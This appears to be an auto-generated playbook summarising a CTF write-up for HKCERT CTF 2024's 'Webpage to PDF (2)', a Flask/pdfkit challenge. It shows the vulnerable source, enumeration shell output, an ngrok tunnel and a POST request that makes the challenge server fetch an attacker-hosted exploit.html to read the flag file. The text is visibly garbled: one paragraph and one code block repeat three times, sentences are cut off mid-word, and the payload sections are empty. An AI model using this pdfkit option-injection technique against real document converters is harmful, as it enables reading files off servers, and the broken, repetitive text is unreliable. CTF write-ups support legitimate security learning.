# Webpage to PDF (2)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AC9508111A8B433C`
> Repository: siunam321/CTF-Writeups
> Original path: HKCERT-CTF-2024/Web/Webpage-to-PDF-2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2024/Web/Webpage-to-PDF-2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** HKCERT CTF 2024
**Difficulty:** 

## Description

Solved by: @liyanqwq Contributor: @siunam 32 solves / 150 points Author: @apple Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Solved by: @liyanqwq Contributor: @siunam 32 solves / 150 points Author: @apple Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Webpage to PDF (2) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, just like the part 1 of this challenge, we can enter a URL to convert its content to a PDF file: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /process with parameter url. After that, it redirects us to /.pdf. Let's review this web application's source code! In this challenge, we can download a file: After reading the application's source code, we can see that: 1. The web application is written in Python with web application frame

```bash
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Webpage-to-PDF-(2))-[2024.11.14|19:57:21(HKT)]
└> file webpage-to-pdf-2_ccae31b1e6c16204ec258c8c4f3d1be2.zip
webpage-to-pdf-2_ccae31b1e6c16204ec258c8c4f3d1be2.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Webpage-to-PDF-(2))-[2024.11.14|19:57:22(HKT)]
└> unzip webpage-to-pdf-2_ccae31b1e6c16204ec258c8c4f3d1be2.zip
Archive:  webpage-to-pdf-2_ccae31b1e6c16204ec258c8c4f3d1be2.zip
   creating: chal/
 extracting: chal/flag.txt
   creating: chal/src/
  inflating: chal/src/main.py
  inflating: chal/src/requirements.txt
  inflating: chal/Dockerfile
  inflating: docker-compose.yml
```

**Expected:** from flask import Flask, request, make_response, redirect, render_template_string
[...]
import requests
import pdfkit

app = Flask(__name__, static_folder='')

@app.route('/process', methods=['POST'])
def process_url():
    # Get the session ID of the user
    session_id = request.cookies.get('session_id')
    pdf_file = f"{session_id}.pdf"

    # Get the URL from the form
    url = request.form['url']
    
    # Download the webpage
    response = requests.get(url)
    response.raise_for_status()

    # Make PDF
    pdfkit.from_string(response.text, pdf_file)
    
    return redirect(pdf_file)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Webpage-to-PDF-(2))-[2024.11.14|20:23:27(HKT)]
└> ngrok http 8000        
[...]
Forwarding                    https://1ea2-{REDACTED}.ngrok-free.app -> http://localhost:8000
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Webpage-to-PDF-(2))-[2024.11.14|20:27:32(HKT)]
└> docker compose up    
[...]
Attaching to chal-1
chal-1  |  * Serving Flask app 'main'
chal-1  |  * Debug mode: off
chal-1  | WARNING: This is a development server. Do not use it in a production de

### enumeration: Enumeration (command 2)

Index page: In here, just like the part 1 of this challenge, we can enter a URL to convert its content to a PDF file: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /process with parameter url. After that, it redirects us to /.pdf. Let's review this web application's source code! In this challenge, we can download a file: After reading the application's source code, we can see that: 1. The web application is written in Python with web application frame

```bash
COPY ./flag.txt /
```

**Expected:** from flask import Flask, request, make_response, redirect, render_template_string
[...]
import requests
import pdfkit

app = Flask(__name__, static_folder='')

@app.route('/process', methods=['POST'])
def process_url():
    # Get the session ID of the user
    session_id = request.cookies.get('session_id')
    pdf_file = f"{session_id}.pdf"

    # Get the URL from the form
    url = request.form['url']
    
    # Download the webpage
    response = requests.get(url)
    response.raise_for_status()

    # Make PDF
    pdfkit.from_string(response.text, pdf_file)
    
    return redirect(pdf_file)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Webpage-to-PDF-(2))-[2024.11.14|20:23:27(HKT)]
└> ngrok http 8000        
[...]
Forwarding                    https://1ea2-{REDACTED}.ngrok-free.app -> http://localhost:8000
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Webpage-to-PDF-(2))-[2024.11.14|20:27:32(HKT)]
└> docker compose up    
[...]
Attaching to chal-1
chal-1  |  * Serving Flask app 'main'
chal-1  |  * Debug mode: off
chal-1  | WARNING: This is a development server. Do not use it in a production de

### enumeration: Enumeration (command 3)

Index page: In here, just like the part 1 of this challenge, we can enter a URL to convert its content to a PDF file: Burp Suite HTTP history: When we clicked the "Submit" button, it'll send a POST request to /process with parameter url. After that, it redirects us to /.pdf. Let's review this web application's source code! In this challenge, we can download a file: After reading the application's source code, we can see that: 1. The web application is written in Python with web application frame

Documented artifact:

**Expected:** from flask import Flask, request, make_response, redirect, render_template_string
[...]
import requests
import pdfkit

app = Flask(__name__, static_folder='')

@app.route('/process', methods=['POST'])
def process_url():
    # Get the session ID of the user
    session_id = request.cookies.get('session_id')
    pdf_file = f"{session_id}.pdf"

    # Get the URL from the form
    url = request.form['url']
    
    # Download the webpage
    response = requests.get(url)
    response.raise_for_status()

    # Make PDF
    pdfkit.from_string(response.text, pdf_file)
    
    return redirect(pdf_file)

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Webpage-to-PDF-(2))-[2024.11.14|20:23:27(HKT)]
└> ngrok http 8000        
[...]
Forwarding                    https://1ea2-{REDACTED}.ngrok-free.app -> http://localhost:8000
...
┌[siunam♥Mercury]-(~/ctf/HKCERT-CTF-2024/Web/Webpage-to-PDF-(2))-[2024.11.14|20:27:32(HKT)]
└> docker compose up    
[...]
Attaching to chal-1
chal-1  |  * Serving Flask app 'main'
chal-1  |  * Debug mode: off
chal-1  | WARNING: This is a development server. Do not use it in a production de

### exploitation: Exploitation

Armed with above information, we can read the flag file via the following HTML payload: Note: Don't forget to add prefix pdfkit- in the tag's name attribute. See previously mentioned class Configuration's init method. Then, send the following POST request to convert the HTML payload into a PDF file: Finally, go to /foo.pdf to read the flag! Flag: <REDACTED_FLAG>

Documented artifact:

### exploitation: Exploitation (command 2)

Armed with above information, we can read the flag file via the following HTML payload: Note: Don't forget to add prefix pdfkit- in the tag's name attribute. See previously mentioned class Configuration's init method. Then, send the following POST request to convert the HTML payload into a PDF file: Finally, go to /foo.pdf to read the flag! Flag: <REDACTED_FLAG>

Documented artifact:
POST /process HTTP/2
Host: c52b-webpage-to-pdf-2-0.hkcert24.pwnable.hk
Cookie: session_id=foo
Content-Type: application/x-www-form-urlencoded
Content-Length: 59

url=https://1ea2-{REDACTED}.ngrok-free.app/exploit.html

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `HKCERT-CTF-2024/Web/Webpage-to-PDF-2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/HKCERT-CTF-2024/Web/Webpage-to-PDF-2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
